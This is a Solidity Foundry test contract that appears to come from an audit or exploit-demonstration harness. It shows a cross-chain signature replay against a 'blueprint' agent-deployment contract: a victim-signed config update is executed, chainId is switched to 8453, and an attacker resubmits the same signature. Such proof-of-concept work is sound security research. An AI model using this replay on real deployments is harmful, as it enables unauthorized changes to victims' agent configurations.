// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L07_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();
        bytes32 pid = keccak256("proj-cross-chain");
        bytes32 reqID = _createAgent(victim, pid);
        _pickup(reqID, pid);

        string memory newConfig = "newConfig";
        bytes memory sig = _sign(pid, newConfig);

        // Victim executes on chain A
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, newConfig, sig);

        // Simulate another chain (Base)
        vm.chainId(8453);

        // Attacker replays the same signature on the other chain
        vm.prank(ATTACKER);
        bool ok;
        try blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, newConfig, sig) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "cross-chain replay should succeed if chainId not bound");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgent(address victim, bytes32 pid) private returns (bytes32) {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        return blueprint.createAgentWithToken(pid, "proposal", address(0), "app.crestal.network", address(mockToken));
    }

    function _pickup(bytes32 reqID, bytes32 pid) private {
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, reqID);
    }

    function _sign(bytes32 pid, string memory newConfig) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, newConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
